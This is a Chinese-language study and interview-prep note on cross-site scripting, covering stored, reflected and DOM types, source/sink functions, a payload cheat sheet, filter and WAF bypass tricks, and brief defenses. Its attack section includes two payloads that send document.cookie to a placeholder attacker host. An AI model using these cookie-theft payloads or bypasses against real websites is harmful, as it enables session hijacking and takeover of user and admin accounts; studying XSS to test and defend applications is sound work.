# XSS 跨站脚本攻击

> 一句话概述：XSS 是把恶意 JS 代码注入网页，让**浏览器替攻击者执行**的攻击。它攻击的是客户端用户而不是服务器，一旦管理员中招，网站后台就完全失控。

## 一、核心速记（★重点）

- ★重点：XSS 全称 Cross-Site Scripting（跨站脚本攻击），因与 CSS 重名，缩写定为 **XSS**。
- ★重点：攻击对象是**浏览器/客户端用户**，不直接攻击服务器；只有浏览器能执行 JS，数据库和后端不解析 JS。
- ★重点（「面试高频」）：漏洞产生两个必要条件——**① 有用户可控的输入点；② 输入内容会在页面输出展示**。只存数据库不展示，无法触发。
- ★重点（「面试高频」）：三大分类——**存储型（入库持久、访客自动中招、高危）；反射型（一次性、靠钓鱼链接诱导点击、中低危）；DOM 型（前端 JS 动态操作 DOM 触发、不依赖后端、多为中低危）**。
- ★重点：根源——**输入、输出两端缺少过滤与转义**；DOM 型根源在前端 JS 代码逻辑缺陷。
- ★重点：验证用 `alert(1)` 弹窗；实战用 `document.cookie` 窃取会话、钓鱼、键盘记录。
- ★重点：属性内输出不能直接用 `<script>`（会被当文本），必须**引号闭合 + 事件注入**。
- ★重点：主流 Payload——`<img src=x onerror=alert(1)>`（自动触发）、`<svg onload=alert(1)>`、`' onclick=alert(1) >`。

## 二、攻击原理

以评论区为例：

1. 攻击者在评论提交恶意 JS；
2. 服务端未过滤，原样存入数据库；
3. 其他用户访问页面，服务端把恶意代码拼进 HTML 返回；
4. 浏览器解析 HTML 时**自动执行 JS**，客户端被攻击。

## 三、三大类型详解

| 类型 | 是否入库 | 触发方式 | 风险 | 典型场景 |
| --- | --- | --- | --- | --- |
| 存储型 | 永久存储 | 任何人访问自动触发 | 高危 | 评论区、留言板、个人资料 |
| 反射型 | 不存储 | 诱导点击特制恶意链接 | 中低危 | 搜索框、URL 传参、错误提示页 |
| DOM 型 | 不存储 | 页面按钮/链接触发前端 DOM 渲染 | 多数中低危 | 前端动态渲染、innerHTML、URL 哈希 |

★重点：反射型依赖服务端"反射"输出（载荷在 URL 里）；DOM 型**不依赖后端**，只要最终由前端 JS 动态 DOM 操作触发脚本，就归类 DOM 型（即使传参方式像反射型）。

## 四、DOM 型 XSS 深入

### 产生条件（Source + Sink）

- **源头 Source**（可控输入源）：`location.href`、`location.search`、`location.hash`、`document.URL`、表单输入、localStorage。
- **出口 Sink**（危险写入函数）：`innerHTML`、`outerHTML`、`document.write`、`eval`、`setTimeout`、事件绑定。

### 实战要点

- 属性内输出（如 `href="输入"`）直接写 `<script>` 无效，用**引号闭合 + 事件注入**：

```html
' onclick=alert(1) >          <!-- 闭合 href 属性，注入点击事件 -->
'><img src=x onerror=alert(1)> <!-- 闭合 a 标签，注入图片错误事件 -->
```

- URL 哈希 `#` 内容不上传服务器，DOM XSS 可绕过 WAF 和后端过滤。
- 带后端交互的 DOM XSS（反射+DOM 混合）载荷在 URL 中可传播，具备实战价值。

## 五、XSS 常用 Payload

### 验证类

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<input onfocus=alert(1) autofocus>
' onclick=alert(1) >
```

### 攻击类（窃取 Cookie）

```html
<script>new Image().src="http://攻击者IP/log?c="+document.cookie</script>
<img src=x onerror="new Image().src='http://xxx/log?c='+document.cookie">
```

### 输出位置与对应手法

| 输出位置 | 手法 |
| --- | --- |
| 标签文本内 | `<script>`、`<img onerror>` 直接执行 |
| 标签属性内 | 引号闭合 + onclick/onmouseover/onerror 事件 |
| URL 位置（href/iframe） | `javascript:alert(document.cookie)` 伪协议 |
| CSS 上下文 | 极少见，了解即可 |

## 六、前端限制绕过

- 输入框 `maxlength` 限制：**F12 删除/改大属性**，或 **BP 抓包改包**（最通用，前端限制管不到数据包）。
- BP 是代理工具不是浏览器，**不会执行 JS、不会弹窗**——看标签是否正常渲染即可判定漏洞。
- 浏览器容错机制：残缺标签自动补全，可构造畸形载荷绕过简单过滤/WAF。

## 七、漏洞危害

危害大小由恶意 JS 功能决定：

1. **盗取 Cookie** 冒充用户登录（无需密码）。
2. 窃取账号密码（本地存储 + 钓鱼弹窗）。
3. 键盘记录、页面篡改、钓鱼欺诈。
4. **管理员 XSS 最严重**：拿到后台会话 = 删库、挂马、长期控制网站。

## 八、防御（输入 + 输出双端）

- **输入防御**：过滤拦截恶意 JS、特殊标签（注意变形代码）。
- **输出防御**（关键）：数据拼进 HTML 前**转义特殊字符**，让浏览器只当文字展示、不执行脚本。

## 九、面试问答（高频）

**Q1：XSS 是什么？攻击对象是谁？**
答：跨站脚本攻击，把恶意 JS 注入网页由浏览器执行；攻击对象是客户端用户（普通用户和后台管理员），不直接攻击服务器。

**Q2：存储型、反射型、DOM 型 XSS 的区别？**
答：存储型入库持久、访客访问自动触发、高危；反射型不存储、一次性、靠恶意链接诱导点击、中低危；DOM 型由前端 JS 动态 DOM 操作触发、不依赖后端渲染、多数中低危。

**Q3：XSS 漏洞怎么产生的？**
答：用户可控输入 + 页面输出展示，且服务端输入输出两端未做过滤转义；DOM 型则是前端 JS 把未过滤数据用高危函数（innerHTML 等）写入 DOM。

**Q4：怎么验证 XSS？**
答：提交 `<script>alert(1)</script>` 或 `<img src=x onerror=alert(1)>`，浏览器弹窗即存在；属性内输出用引号闭合+事件注入；BP 不弹窗，看标签渲染即可。

**Q5：XSS 有什么危害？**
答：窃取 Cookie 冒充登录、窃取密码、键盘记录、页面钓鱼篡改；拿到管理员会话可直接控制网站后台。

**Q6：如何防御 XSS？**
答：输入过滤 + 输出转义双端防护；输出转义是根本，让恶意代码只当文本展示不被执行。

## 十、记忆要点

- 口诀：**输入不过滤、输出不转义，浏览器替黑客执行 JS**。
- 分类口诀：**存储持久全员中招，反射链接点一次没，DOM 前端动态玩**。
- Payload 口诀：**文本 img+onerror，属性引号加事件，URL 伪协议 javascript:**。

## 十一、XSS 测试标签速查表

| 标签 | 触发方式 | Payload 示例 |
| --- | --- | --- |
| script | 直接执行 | `<script>alert(1)</script>` |
| img | 加载失败自动触发 | `<img src=x onerror=alert(1)>` |
| svg | 页面加载自动执行 | `<svg onload=alert(1)>` |
| a | 点击触发 | `<a href="javascript:alert(1)">点我</a>` |
| input | 自动聚焦触发 | `<input onfocus=alert(1) autofocus>` |
| iframe | 内嵌页面 | `<iframe src="javascript:alert(1)">` |
| details | 点击展开触发 | `<details open ontoggle=alert(1)>` |

## 十二、XSS 自动化工具

- **XSStrike**：主流 XSS 专项扫描工具，自动生成变形 Payload 绕过过滤器。
- **XSS-Labs 靶场**：XSS 专项练习。
- 综合扫描器（AWVS/Xray）可扫基础 XSS，DOM XSS 和复杂绕过必须手工。

## 十三、XSS 与 WAF 绕过

| 绕过思路 | 示例 |
| --- | --- |
| 大小写 | `<ScRiPt>alert(1)</sCrIpT>` |
| 编码 | HTML 实体、URL 编码、Unicode |
| 事件替换 | script 被过滤用 img/svg/onerror |
| 标签截断 | `</script><script>alert(1)</script>` |
| 浏览器容错 | 残缺标签自动补全执行 |

★重点：XSS 验证用弹窗、实战用窃取 Cookie——**拿到管理员会话=拿下网站后台**，这是 XSS 最高价值场景。
